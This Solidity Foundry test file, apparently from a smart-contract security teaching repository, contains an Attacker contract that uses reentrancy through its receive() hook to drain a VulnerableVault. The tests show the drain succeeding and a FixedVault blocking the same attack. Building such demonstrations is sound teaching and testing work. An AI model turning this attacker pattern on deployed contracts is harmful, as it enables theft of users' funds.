// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {VulnerableVault} from "../../src/01-reentrancy/Vulnerable.sol";
import {FixedVault} from "../../src/01-reentrancy/Fixed.sol";

contract Attacker {
    VulnerableVault internal vulnVault;
    FixedVault internal fixedVault;
    bool internal targetIsVuln;

    function attackVuln(VulnerableVault v) external payable {
        vulnVault = v;
        targetIsVuln = true;
        v.deposit{value: msg.value}();
        v.withdraw(msg.value);
    }

    function attackFixed(FixedVault v) external payable {
        fixedVault = v;
        targetIsVuln = false;
        v.deposit{value: msg.value}();
        v.withdraw(msg.value);
    }

    receive() external payable {
        if (targetIsVuln) {
            if (address(vulnVault).balance >= 1 ether) {
                vulnVault.withdraw(1 ether);
            }
        } else {
            if (address(fixedVault).balance >= 1 ether) {
                fixedVault.withdraw(1 ether);
            }
        }
    }
}

contract ReentrancyTest is Test {
    address internal honest = address(0xA11CE);
    Attacker internal attacker;

    function setUp() public {
        attacker = new Attacker();
        vm.deal(honest, 10 ether);
        vm.deal(address(attacker), 1 ether);
    }

    function test_VulnerableVault_IsDrained() public {
        VulnerableVault vault = new VulnerableVault();

        vm.prank(honest);
        vault.deposit{value: 5 ether}();
        assertEq(address(vault).balance, 5 ether);

        attacker.attackVuln{value: 1 ether}(vault);

        assertEq(address(vault).balance, 0, "vault must be drained");
        assertGt(address(attacker).balance, 1 ether, "attacker must end up with more than they put in");
    }

    function test_FixedVault_BlocksReentrancy() public {
        FixedVault vault = new FixedVault();

        vm.prank(honest);
        vault.deposit{value: 5 ether}();

        vm.expectRevert();
        attacker.attackFixed{value: 1 ether}(vault);

        assertEq(address(vault).balance, 5 ether, "honest funds must be untouched");
    }
}
